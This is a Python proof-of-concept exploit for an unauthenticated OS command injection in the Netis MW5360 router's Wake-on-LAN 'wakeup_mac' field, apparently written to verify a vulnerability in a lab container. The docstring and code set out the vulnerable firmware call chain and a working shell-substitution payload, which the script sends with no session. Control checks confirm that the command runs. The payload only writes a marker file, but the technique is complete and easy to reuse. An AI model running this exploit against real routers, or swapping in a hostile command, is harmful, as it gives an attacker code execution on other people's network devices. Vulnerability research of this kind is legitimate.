#!/usr/bin/env python3
"""VULN-mw5360-03 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the Wake-on-LAN `wakeup_mac` field (CWE-78).

Vendor /bin/netis.cgi (MIPS32-LE); POST /cgi-bin/skk_set.cgi -> skk_set
(0x419790) -> loop_set (0x4193b4).  Setter table entry 59 (0x43b2a0,
20-byte entries) is:

    {"wakeup_set", setWOL (0x414cc0), 0, 0, 0}

The entry is selected by the presence of a request field named `wakeup_set`
(loop_set does get_form_value(params, entry.name)).  setWOL (0x414cc0):

    get_form_value(params, "wakeup_mac")        (0x4279c4)
    RunSystemCmd("%s %s", "skk_set.c", ...,    (0x4279d0, call 0x414d24)
                 ex_wol (0x4409a4), <wakeup_mac>)

`wakeup_mac` is taken verbatim - setWOL performs no character check at all
on it.  RunSystemCmd hands the assembled string to a shell, so a command
substitution payload in wakeup_mac is evaluated:

    wakeup_mac = `echo${IFS}PWNED>/tmp/mk_x`

The handler is reachable without a session: skk_set.cgi is flags=1 and the
default MIB lets IGD_GetCgiHandler (0x407900) through.  The PoC sends no
Cookie and asserts routerState's login_flag is "0".

Checks (all must hold for PASS):
  1. baseline: the marker file does not exist;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign wakeup_mac=00:11:22:33:44:55 with wakeup_set=1 creates
     no marker;
  4. control: the payload in wakeup_mac but WITHOUT the wakeup_set field
     (loop_set never dispatches to setWOL; the server answers ["-1"]) creates
     no marker;
  5. trigger: wakeup_set=1 and wakeup_mac=`echo${IFS}PWNED_<nonce}>/tmp/mk_<nonce>`
     creates the marker with the expected content.

Observation inside the lab container uses `docker exec` (the image publishes
only 80/tcp); that is a lab helper, documented in the report.

Usage:
    python3 poc/vuln-mw5360-03-cmdinj-wakeup-mac.py --target http://127.0.0.1:56212
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-03-cmdinj-wakeup-mac.py --target 127.0.0.1 --port 56212
"""
import argparse
import os
import re
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def post_skk_set(base, fields):
    payload = urllib.parse.urlencode(fields).encode()
    return http_request(
        f"{base}{SET_PATH}", method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        data=payload)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    n = nonce()
    print(f"target={base} nonce={n or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    tag = (n or "nononce").replace("-", "_")
    marker = f"/tmp/wolmk_{tag}"
    marker_content = f"WOLPWN_{tag}"

    checks = Checks()

    # 1) baseline
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("baseline: marker file is absent", "ABSENT" in out, f"out={out.strip()!r}")

    # 2) unauthenticated
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # 3) control: benign wakeup_mac
    st, body = post_skk_set(base, {
        "wakeup_set": "1", "wakeup_mac": "00:11:22:33:44:55",
        "app": "wakeup", "wl_link": "0",
    })
    time.sleep(0.5)
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("control: benign wakeup_mac=00:11:22:33:44:55 creates no marker",
               "ABSENT" in out, f"HTTP {st} body={body.strip()[:40]!r} out={out.strip()!r}")

    # 4) control: payload without the wakeup_set dispatch field
    payload = f"`echo${{IFS}}{marker_content}>{marker}`"
    st, body = post_skk_set(base, {
        "wakeup_mac": payload, "app": "wakeup", "wl_link": "0",
    })
    time.sleep(0.5)
    rc, out = dexe(container, f"if [ -e {marker} ]; then echo EXISTS; else echo ABSENT; fi")
    checks.add("control: payload without wakeup_set does not dispatch (no marker)",
               "ABSENT" in out, f"HTTP {st} body={body.strip()[:40]!r} out={out.strip()!r}")

    # 5) trigger
    st, body = post_skk_set(base, {
        "wakeup_set": "1", "wakeup_mac": payload,
        "app": "wakeup", "wl_link": "0",
    })
    print(f"trigger: POST {SET_PATH} wakeup_set=1 wakeup_mac={payload!r} -> HTTP {st} body={body.strip()[:60]!r}")
    content = ""
    for _ in range(10):
        rc, out = dexe(container, f"cat {marker} 2>/dev/null")
        content = out
        if marker_content in content:
            break
        time.sleep(0.3)
    checks.add("trigger: OS command executed - marker written with expected content",
               marker_content in content, f"marker={marker} content={content.strip()[:80]!r}")

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = (f"unauth POST {SET_PATH} wakeup_set=1&wakeup_mac=`echo${{IFS}}{marker_content}>{marker}` "
          f"reached RunSystemCmd('%s %s', ex_wol, wakeup_mac): marker {marker} contains "
          f"{content.strip()[:60]!r}; benign MAC and no-wakeup_set controls created nothing; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
